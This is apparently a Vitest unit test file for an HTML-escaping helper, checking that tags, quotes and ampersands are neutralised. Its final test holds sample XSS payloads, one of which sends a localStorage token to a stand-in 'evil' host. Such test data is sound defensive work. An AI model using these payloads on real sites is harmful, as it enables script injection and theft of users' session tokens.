import { describe, expect, it } from 'vitest'

import { escapeHtml } from './html'

describe('escapeHtml', () => {
  it('转义可执行标签,使其不再是标签', () => {
    const out = escapeHtml('<img src=x onerror=alert(document.domain)>')
    expect(out).not.toContain('<')
    expect(out).not.toContain('>')
    expect(out).toBe('&lt;img src=x onerror=alert(document.domain)&gt;')
  })

  it('转义全部五个特殊字符(含引号,防止逃出属性值)', () => {
    expect(escapeHtml(`&<>"'`)).toBe('&amp;&lt;&gt;&quot;&#39;')
  })

  it('& 必须最先被处理而不是被二次转义', () => {
    // 若先转义 < 再转义 &,会得到 &amp;lt;;一次扫描的实现不会
    expect(escapeHtml('<')).toBe('&lt;')
    expect(escapeHtml('&lt;')).toBe('&amp;lt;') // 已经是实体的文本按字面显示,而不是被当成 <
  })

  it('普通文本(含中文)原样返回', () => {
    expect(escapeHtml('周三训练 张三(2023010101)')).toBe('周三训练 张三(2023010101)')
  })

  it('非字符串输入也安全(数字、null、undefined)', () => {
    expect(escapeHtml(42)).toBe('42')
    expect(escapeHtml(null)).toBe('null')
    expect(escapeHtml(undefined)).toBe('undefined')
  })

  it('已知 XSS 载荷全部被中和:转义结果里不再含任何可被解析为标签的 <', () => {
    const payloads = [
      '<script>alert(1)</script>',
      '"><svg onload=alert(1)>',
      "'><img src=x onerror=alert(1)>",
      '<iframe src="javascript:alert(1)">',
      '</div><script>fetch("//evil/"+localStorage.acm_token)</script>',
    ]
    for (const p of payloads) expect(escapeHtml(p)).not.toMatch(/[<>"']/)
  })
})
